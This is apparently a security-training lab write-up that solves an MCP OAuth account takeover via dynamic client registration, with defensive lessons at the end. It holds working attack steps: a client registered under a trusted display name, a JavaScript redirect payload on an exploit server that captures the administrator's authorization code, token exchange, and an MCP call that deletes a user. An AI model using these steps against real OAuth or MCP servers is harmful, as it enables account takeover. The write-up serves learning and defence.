# Lab 6 — MCP OAuth account takeover via dynamic client registration

- **Lab Name:** MCP OAuth account takeover via dynamic client registration
- **Topic:** MCP Server Vulnerabilities (Lab 6 of 6 — LAST lab of the 274-lab plan)
- **Vulnerability Type:** OAuth / MCP authorization — consent remembered by client display name, not client_id
- **Difficulty:** Expert
- **Status:** SOLVED 29 Nov 2026 (banner verified: "Congratulations, you solved the lab!")

## Solution

The MCP server's OAuth authorization server remembers consent by the client's **display name** (`client_name`), not by its `client_id`. Any client can register with any name, so an attacker registers a malicious client named `Shop Assistant` — the same name as the official client the administrator already approved — with a redirect URI on the attacker's exploit server. When the administrator is sent to the authorization endpoint for that client, the server skips the consent screen (it thinks consent was already given for "Shop Assistant") and sends the administrator's authorization code straight to the attacker's redirect URI. The code is exchanged for an access token (PKCE S256), and the token is used as a Bearer token on `POST /mcp` to call tools as administrator — `delete_user` removes carlos and the lab is solved.

### Steps (all via curl/Python, script `/tmp/mcp_lab6.py`)

1. **Map the authorization server.** `GET /mcp` without a token → `401` with a `WWW-Authenticate` header pointing to `/.well-known/oauth-protected-resource`. That document lists the authorization server (the lab host itself). `GET /.well-known/oauth-authorization-server` returns the metadata:
   - `authorization_endpoint`: `https://<lab>/oauth/authorize`
   - `token_endpoint`: `https://<lab>/oauth/token`
   - `registration_endpoint`: `https://<lab>/oauth/register`
   - Only the `S256` PKCE method is supported; `token_endpoint_auth_methods_supported: ["none"]`.
2. **Register the malicious client** (same display name as the official client):
   ```
   POST /oauth/register
   Content-Type: application/json

   {"client_name":"Shop Assistant",
    "redirect_uris":["https://exploit-0a3e00f604c9b47f80fb02af018b0086.exploit-server.net/callback"]}
   ```
   → `201`, `client_id: d03ZSZV0OEfEyyBB4QTYFaIX1V1dO0JS`. The server registers it even though the redirect URI is not a loopback address.
3. **PKCE.** Verifier `dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk`, S256 challenge `E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM`.
4. **Store the exploit** on the exploit server (body):
   ```html
   <script>
   location = 'https://0ae200d704f0b4258024033a00990086.web-security-academy.net/oauth/authorize?response_type=code&client_id=d03ZSZV0OEfEyyBB4QTYFaIX1V1dO0JS&redirect_uri=https://exploit-0a3e00f604c9b47f80fb02af018b0086.exploit-server.net/callback&state=1&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256';
   </script>
   ```
   Then **Deliver exploit to victim**.
5. **Steal the code.** The victim (administrator) is redirected to `/callback?code=...` on the exploit server — the access log showed the code on the first poll (`VU5mtuoDSuJWLrtu6oSRqibqSFUquUZ6`).
6. **Exchange the code for a token:**
   ```
   POST /oauth/token
   Content-Type: application/x-www-form-urlencoded

   grant_type=authorization_code&code=<stolen-code>&client_id=d03ZSZV0OEfEyyBB4QTYFaIX1V1dO0JS&redirect_uri=https://exploit-0a3e00f604c9b47f80fb02af018b0086.exploit-server.net/callback&code_verifier=dBjftJeZ4CVP-mB92K27uhbUJU1p1r_wW1gFWFOEjXk
   ```
   → `200`, `access_token` returned.
7. **Use the token on the MCP server.** `POST /mcp` `initialize` with `Authorization: Bearer <token>` → `200`, server `shop-mcp`. `tools/list` shows the shop tools. `get_account_details` returns `{"username": "administrator", "email": ""}` — confirmed authenticated as administrator. `tools/call` `delete_user` with `{"username": "carlos"}` → `Deleted carlos`. Fresh `GET /` shows **"Congratulations, you solved the lab!"**.

## Practical Explanation

OAuth consent is supposed to be bound to a specific registered client (its `client_id`). Here the server binds it to the human-readable `client_name` instead — a value any registrant can freely choose. Dynamic client registration lets anyone create a client with any name, so the attacker simply reuses the trusted name "Shop Assistant". The administrator's browser then authorizes the attacker's client without ever seeing a consent screen, and the authorization code flows to the attacker's redirect URI. From there it is a standard authorization-code exchange, and the resulting access token is a full administrator credential for the MCP server.

## Lessons Learned

- Consent must be keyed by `client_id`, never by a display name the client itself chooses.
- Dynamic client registration must restrict redirect URIs (loopback-only for native apps, or a strict allowlist) — an arbitrary exploit-server URI should never be accepted for a client impersonating a trusted app.
- An authorization code delivered to an attacker-controlled redirect URI is as good as the victim's password for that OAuth-protected resource.
- The `/.well-known/oauth-protected-resource` and `/.well-known/oauth-authorization-server` documents hand an attacker the full endpoint map; the flaw is in the consent logic, not in the discovery.
- Small gotcha: the `authorization_servers` value in the protected-resource document is just the host — the actual metadata URL is `/.well-known/oauth-authorization-server` on that host.
